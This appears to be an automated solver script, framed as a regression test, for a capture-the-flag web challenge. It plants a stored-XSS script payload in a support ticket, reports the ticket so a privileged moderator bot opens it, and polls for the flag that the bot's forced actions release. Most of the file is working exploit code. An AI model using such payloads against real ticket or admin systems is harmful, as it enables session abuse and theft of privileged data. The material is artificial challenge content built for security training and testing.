#!/usr/bin/env python3
"""
H2 "Report to Admin" — automated solver (regression test).

Intended path (stored XSS in a privileged bot's browser; OWASP A05:2025):
  1. A ticket's BODY is rendered unescaped. Create a ticket whose body is a <script> payload.
  2. "Пожаловаться" makes the headless moderator bot open the ticket as the moderator.
  3. The panel contains only the internal draft. The script delegates the viewed revision,
     then asks the separate issuing role to release its conclusion.
  4. Poll our own ticket for the issued conclusion.

Standard library only. Usage: python solve.py [base_url]   (default http://localhost:8080)
"""
import re
import sys
import time
import urllib.parse
import urllib.request
import http.cookiejar

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://localhost:8080").rstrip("/")
FLAG_RE = re.compile(r"DataCity\{[0-9A-Za-z_]+\}")

# The moderator reads the admin-only /panel and posts the flag back as a comment on this ticket.
# location.pathname keeps it tied to whichever ticket the bot opened (no hard-coded id needed).
PAYLOAD = (
    '<script>'
    '(async()=>{'
    'await fetch(location.pathname+"/delegate",{method:"POST"});'
    'await fetch(location.pathname+"/issue",{method:"POST"});'
    '})();'
    '</script>'
)

_opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))


def get(path):
    with _opener.open(BASE + path, timeout=30) as r:
        return r.geturl(), r.read().decode("utf-8", "replace")


def post(path, data):
    req = urllib.request.Request(BASE + path, data=urllib.parse.urlencode(data).encode())
    with _opener.open(req, timeout=45) as r:
        return r.geturl(), r.read().decode("utf-8", "replace")


def solve():
    print(f"[*] target: {BASE}")
    get("/")  # establish a session

    url, _ = post("/tickets", {"title": "Не входит в личный кабинет", "body": PAYLOAD})
    tid = url.rstrip("/").rsplit("/", 1)[-1]
    print(f"[+] created ticket #{tid} with stored-XSS payload")

    # sanity: /panel is not reachable without the moderator session
    try:
        _, p = get("/panel")
        if "DataCity{" in p:
            print("[!] /panel leaked the flag without the moderator session — unexpected")
    except urllib.error.HTTPError as e:
        print(f"[+] /panel is moderator-only (direct access -> HTTP {e.code})")

    post(f"/ticket/{tid}/report", {})
    print("[*] reported to the moderator; waiting for the bot to open the ticket...")

    for _ in range(20):
        _, html = get(f"/ticket/{tid}")
        m = FLAG_RE.search(html)
        if m:
            print(f"[+] FLAG: {m.group(0)}")
            return
        time.sleep(3)
    raise SystemExit("[!] no flag comment appeared — the bot or the exfil step did not complete")


if __name__ == "__main__":
    solve()
